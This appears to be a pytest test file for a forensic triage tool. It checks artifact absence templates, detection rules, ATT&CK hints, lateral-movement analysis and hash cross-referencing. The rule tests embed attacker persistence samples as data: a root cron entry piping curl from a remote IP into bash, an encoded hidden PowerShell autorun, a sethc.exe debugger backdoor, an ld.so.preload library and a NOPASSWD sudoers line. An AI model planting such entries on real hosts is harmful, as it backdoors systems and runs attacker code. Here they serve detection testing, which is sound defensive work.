"""Phase F16: the evidence F0 to F15 interpret is used by the tools, not only searched. Absence templates over
host artifacts, builtin rules over them, ATT&CK technique hints, and the analyses that read them (lateral
movement, the triage brief, the cross reference)."""
import pytest

from casestrata.core import expect, normalize, rules
from casestrata.core.analysis import crossref, lateral, triage
from casestrata.core import board
from query_case import SECOND, T0, Case, reader, rec

NORM = normalize.default()
HOUR = 3600 * SECOND
WINDOW = {"host": "ws01", "from_us": T0 + 2 * HOUR, "to_us": T0 + 3 * HOUR}


@pytest.fixture
def case(tmp_path):
    made = Case(tmp_path)
    yield made
    made.close()


def ran(i, name, at):
    return rec(f"p{i}", at=at, artifact="prefetch", channel="", lane="process", summary="prefetch",
               columns={"event_type": "process_executed", "process_name": name})


# --- templates ------------------------------------------------------------------------------------------

def test_prefetch_says_a_program_ran_and_did_not(case):
    case.stream([ran(i, "evil.exe" if i == 5 else "notepad.exe", T0 + i * HOUR // 2) for i in range(12)], artifact="prefetch",
                name="C/Windows/Prefetch/NOTEPAD.EXE-D8414F97.pf")
    with reader(case) as conn:
        present = expect.evaluate(conn, "win_prefetch_run", {**WINDOW, "process": "evil.exe"})
        absent = expect.evaluate(conn, "win_prefetch_run", {**WINDOW, "process": "mimikatz.exe"})
    assert present.result == "present" and present.hits_total == 1
    assert absent.result == "absent"


def _system_hive(case, records):
    case.stream(records, artifact="registry", name="C/Windows/System32/config/SYSTEM")
    case.conn.execute("UPDATE streams SET parser_version = '2'")    # the registry parser that reads BAM
    case.conn.commit()


def test_bam_is_not_absent_in_a_hive_that_has_no_bam_key(case):
    # Windows 7 or 8.1: the SYSTEM hive covers the window, but BAM came with Windows 10 1709
    _system_hive(case, [rec(f"s{i}", at=T0 + i * HOUR // 2, artifact="registry", channel="system", lane="system",
                            summary="svc", columns={"event_code": "service", "event_type": "service_configured"})
                        for i in range(12)])
    with reader(case) as conn:
        found = expect.evaluate(conn, "win_bam_run", {**WINDOW, "process": "evil.exe"})
    assert found.result == "unverifiable"


def test_bam_says_a_program_ran_and_did_not_where_the_key_is(case):
    _system_hive(case, [rec(f"b{i}", at=T0 + i * HOUR // 2, artifact="registry", channel="system", lane="process",
                            summary="bam", columns={"event_code": "bam", "event_type": "process_executed",
                                                    "process_name": "evil.exe" if i == 5 else "notepad.exe"})
                        for i in range(12)])
    with reader(case) as conn:
        assert expect.evaluate(conn, "win_bam_run", {**WINDOW, "process": "evil.exe"}).result == "present"
        assert expect.evaluate(conn, "win_bam_run", {**WINDOW, "process": "mimikatz.exe"}).result == "absent"


def test_a_template_is_not_absent_when_the_file_it_is_judged_through_was_not_collected(case):
    # only Chrome's Cookies: the browser unit covers the window, but History, where visits are, is not there
    case.stream([rec(f"c{i}", at=T0 + i * HOUR // 2, artifact="browser", channel="", lane="web", summary="cookie",
                     columns={"event_code": "cookie", "event_type": "cookie_set"}) for i in range(12)],
                artifact="browser", name="C/Users/bob/AppData/Local/Google/Chrome/User Data/Default/Network/Cookies")
    with reader(case) as conn:
        found = expect.evaluate(conn, "browser_visit", WINDOW)
    assert found.result == "unverifiable"
    assert [(r["code"], r.get("entry")) for r in found.reasons] == [("not_collected", "chromium_history")]


def test_a_usb_device_and_a_recycle_bin_deletion_are_judged(case):
    case.stream([rec(f"u{i}", at=T0 + i * HOUR // 2, artifact="registry", channel="system", lane="system", summary="usb",
                     columns={"event_code": "usb_device", "event_type": "device_connected"}) for i in range(12)],
                artifact="registry")
    case.stream([rec(f"r{i}", at=T0 + i * HOUR // 2, artifact="recycle_bin", channel="", lane="file", summary="deleted",
                     columns={"event_type": "file_deleted", "file_path": f"C:\\x{i}.docx"}) for i in range(12)],
                artifact="recycle_bin")
    with reader(case) as conn:
        assert expect.evaluate(conn, "win_usb_device", WINDOW).result == "present"
        assert expect.evaluate(conn, "win_recycle_bin_delete", WINDOW).result == "present"


def test_prefetch_kept_as_text_is_not_interpreted_so_never_absent(case):
    case.stream([rec(f"t{i}", at=T0 + i * HOUR // 2, artifact="text", channel="x", columns={}) for i in range(12)],
                artifact="text", name="C/Windows/Prefetch/CMD.EXE-0BD30981.pf")
    with reader(case) as conn:
        verdict = expect.evaluate(conn, "win_prefetch_run", {**WINDOW, "process": "cmd.exe"})
    assert verdict.result != "absent"
    assert any(r["code"] == "not_interpreted" and r.get("entry") == "prefetch" for r in verdict.reasons)


def test_every_template_of_host_artifacts_names_an_interpreted_entry():
    from casestrata.core.normalize import artifacts
    table = artifacts.table()
    host = [t for t in expect.policy_mod.builtin().templates.values() if t.needs]
    assert len(host) >= 19
    assert all(table.entry(t.needs).status == "interpreted" for t in host)


# --- rules ---------------------------------------------------------------------------------------------

RULES = rules.builtin(NORM)


def hits(fields, artifact):
    got = NORM.apply(fields, artifact)
    view = rules.view_of(artifact, got.channel, got.event_code, got.lane, got.columns, got.attrs, got.host)
    return RULES.match(view)


def test_every_builtin_rule_compiles():
    assert [r.uid for r in RULES.rules if not r.active] == []


@pytest.mark.parametrize("fields, artifact, rule", [
    ({"kind": "autorun", "hive": "software", "location": "Software\\Microsoft\\Windows\\CurrentVersion\\Run", "name": "upd",
      "command": "C:\\Users\\bob\\AppData\\Roaming\\upd.exe"}, "registry", "cs-0101-autorun-user-writable"),
    ({"kind": "autorun", "hive": "software", "location": "Software\\Microsoft\\Windows\\CurrentVersion\\Run", "name": "upd",
      "command": "powershell.exe -nop -w hidden -enc SQBFAFgA"}, "registry", "cs-0102-autorun-powershell"),
    ({"kind": "autorun", "hive": "software",
      "location": "Microsoft\\Windows NT\\CurrentVersion\\Image File Execution Options\\sethc.exe", "name": "Debugger",
      "command": "C:\\Windows\\System32\\cmd.exe"}, "registry", "cs-0104-ifeo-debugger"),
    ({"kind": "autorun", "hive": "software", "location": "Microsoft\\Windows NT\\CurrentVersion\\Winlogon", "name": "Userinit",
      "command": "C:\\Windows\\system32\\userinit.exe,C:\\x\\evil.exe"}, "registry", "cs-0105-winlogon-changed"),
    ({"kind": "preload_library", "file": "etc/ld.so.preload", "text": "/usr/lib/libevil.so"}, "linux_config", "cs-0113-ld-preload"),
    ({"kind": "cron_job", "file": "etc/crontab", "schedule": "* * * * *", "user": "root",
      "command": "curl -s http://203.0.113.9/x | bash"}, "linux_config", "cs-0114-cron-download"),
    ({"kind": "sudo_rule", "file": "etc/sudoers.d/x", "text": "bob ALL=(ALL) NOPASSWD: ALL", "user": "bob", "nopasswd": "true"},
     "linux_config", "cs-0115-sudo-nopasswd"),
])
def test_host_artifact_rules_hit(fields, artifact, rule):
    assert rule in hits(fields, artifact)


def test_a_value_that_ends_in_a_backslash_keeps_it_and_does_not_escape_the_wildcard():
    # before F16, contains put '*' after the value and read the two together: '\AppData\*' asked for a '*'
    matcher = rules._matcher(["contains"], "\\AppData\\")
    assert matcher("C:\\Users\\bob\\AppData\\Roaming\\x.exe") and not matcher("C:\\AppDataX")
    assert rules._matcher(["startswith"], "C:\\Users\\")("C:\\Users\\bob")
    assert rules._matcher(["endswith"], "\\Winlogon")("Microsoft\\Windows NT\\CurrentVersion\\Winlogon")
    assert rules._matcher([], "a*b")("aXXb") and rules._matcher([], "a\\*b")("a*b") and not rules._matcher([], "a\\*b")("aXb")


def test_a_stock_winlogon_value_is_no_hit():
    stock = {"kind": "autorun", "hive": "software", "location": "Microsoft\\Windows NT\\CurrentVersion\\Winlogon",
             "name": "Userinit", "command": "C:\\Windows\\system32\\userinit.exe,"}
    assert "cs-0105-winlogon-changed" not in hits(stock, "registry")


# --- ATT&CK hints -------------------------------------------------------------------------------------

def test_a_mapping_names_technique_hints_and_a_step_shows_them(case):
    assert NORM.attack_of("registry", "software", "autorun") == ("T1547.001", "T1546.012", "T1547.004")
    assert NORM.attack_of("linux_config", "", "cron_job") == ("T1053.003",)
    assert NORM.attack_of("evtx", "Security", "4624") == ()                 # a logon alone hints at nothing
    out = case.stream([rec("c1", columns={"event_code": "1102", "event_type": "log_cleared"})])
    with reader(case) as conn:
        cite = conn.execute("SELECT event_uid FROM events WHERE stream_id = ?", (out._stream.stream_id,)).fetchone()[0]
        from casestrata.core import ids
        assert board.technique_hints(conn, ids.format_cite("ev", cite)) == ["T1070.001"]


# --- analyses -------------------------------------------------------------------------------------------

def test_lateral_movement_reads_client_traces_and_share_access(case):
    case.stream([rec("k1", at=T0, host="ws01", artifact="registry", channel="ntuser", lane="network", summary="rdp",
                     columns={"event_code": "rdp_server", "event_type": "rdp_client_connect", "domain": "srv01",
                              "target_account": "corp\\bob"})], artifact="registry")
    case.stream([rec("s1", at=T0 + HOUR, host="srv01", artifact="evtx", channel="Security", lane="file", summary="share",
                     columns={"event_code": "5140", "event_type": "share_accessed", "src_ip": "10.0.0.5",
                              "actor_account": "corp\\bob"})])
    with reader(case) as conn:
        found = lateral.lateral_movement(conn)
    methods = {(h.method, h.src, h.dst) for h in found.items}
    assert ("rdp_client", "ws01", "srv01") in methods
    assert ("smb_share", "10.0.0.5", "srv01") in methods


def test_a_failed_login_of_btmp_is_no_hop_and_a_login_of_wtmp_is(case):
    case.stream([rec(f"b{i}", at=T0 + i * SECOND, host="web01", artifact="utmp", channel="btmp", lane="auth",
                     summary="failed", columns={"event_code": "failed_login", "event_type": "logon", "outcome": "failure",
                                                "src_ip": "203.0.113.7", "target_account": "root"}) for i in range(3)],
                artifact="utmp")
    case.stream([rec("w1", at=T0 + HOUR, host="web01", artifact="utmp", channel="wtmp", lane="auth", summary="login",
                     columns={"event_code": "login", "event_type": "logon", "outcome": "success",
                              "src_ip": "198.51.100.9", "target_account": "kim"})], artifact="utmp")
    with reader(case) as conn:
        found = lateral.lateral_movement(conn)
    assert {(h.method, h.src) for h in found.items} == {("remote_login", "198.51.100.9")}


def test_the_brief_sums_up_execution_persistence_and_devices(case):
    case.stream([ran(i, "evil.exe", T0 + i * SECOND) for i in range(3)], artifact="prefetch")
    case.stream([rec("a1", at=T0, artifact="registry", channel="software", lane="system", summary="autorun",
                     columns={"event_code": "autorun", "event_type": "autorun_configured"}, attrs={"autorun_name": "upd"})],
                artifact="registry")
    with reader(case) as conn:
        found = triage.brief(conn)
    summary = {f.kind: f for f in found.items if f.kind.startswith("summary:")}
    assert summary["summary:execution"].detail["top"][0] == {"name": "evil.exe", "count": 3}
    assert summary["summary:configuration"].detail["count"] == 1
    assert all(f.level == "informational" for f in summary.values())


def test_the_cross_reference_of_a_hash_joins_amcache_and_an_edr_record(case):
    sha1 = "0a4d55a8d778e5022fab701977c5d840bbc486d0"
    case.stream([rec("m1", at=T0, artifact="registry", channel="amcache", lane="process", summary="amcache",
                     columns={"event_code": "amcache_file", "event_type": "file_listed_in_amcache", "process_name": "x.exe"},
                     attrs={"sha1": sha1}, fields={"path": "x.exe", "sha1": sha1})], artifact="registry")
    # the raw records hold the hash, as the registry parser's and an EDR's do: the cross reference finds a
    # record by the words of its raw text before it compares the attribute (patch 4)
    case.stream([rec("e1", at=T0 + HOUR, artifact="mde", channel="DeviceProcessEvents", lane="process", summary="proc",
                     columns={"event_code": "ProcessCreated", "event_type": "process_start", "process_name": "x.exe"},
                     attrs={"sha1": sha1}, fields={"SHA1": sha1.upper()})], artifact="mde")     # the normalizer keeps a hash in lower case
    with reader(case) as conn:
        found = crossref.cross_reference(conn, "hash", sha1.upper())
    assert sorted(h.artifact for h in found.items) == ["mde", "registry"]
    assert {m["field"] for h in found.items for m in h.fields} == {"sha1"}


def test_the_brief_sums_up_what_was_present(case):
    case.stream([rec(f"s{i}", at=T0 + i * SECOND, artifact="registry", channel="system", lane="process", summary="shim",
                     columns={"event_code": "shimcache", "event_type": "file_listed_in_shimcache", "process_name": "tool.exe"})
                 for i in range(2)], artifact="registry")
    with reader(case) as conn:
        found = triage.brief(conn)
    (presence,) = [f for f in found.items if f.kind == "summary:presence"]
    assert presence.detail["top"] == [{"name": "tool.exe", "count": 2}]


def test_the_cross_reference_of_a_host_finds_its_own_name_record(case):
    case.stream([rec("h1", at=T0, host="ws01", artifact="registry", channel="system", lane="system", summary="name",
                     columns={"event_code": "computer_name", "event_type": "host_identity"}, attrs={"workstation": "WS01"})],
                artifact="registry")
    with reader(case) as conn:
        found = crossref.cross_reference(conn, "host", "ws01")
    assert "workstation" in {m["field"] for hit in found.items for m in hit.fields}
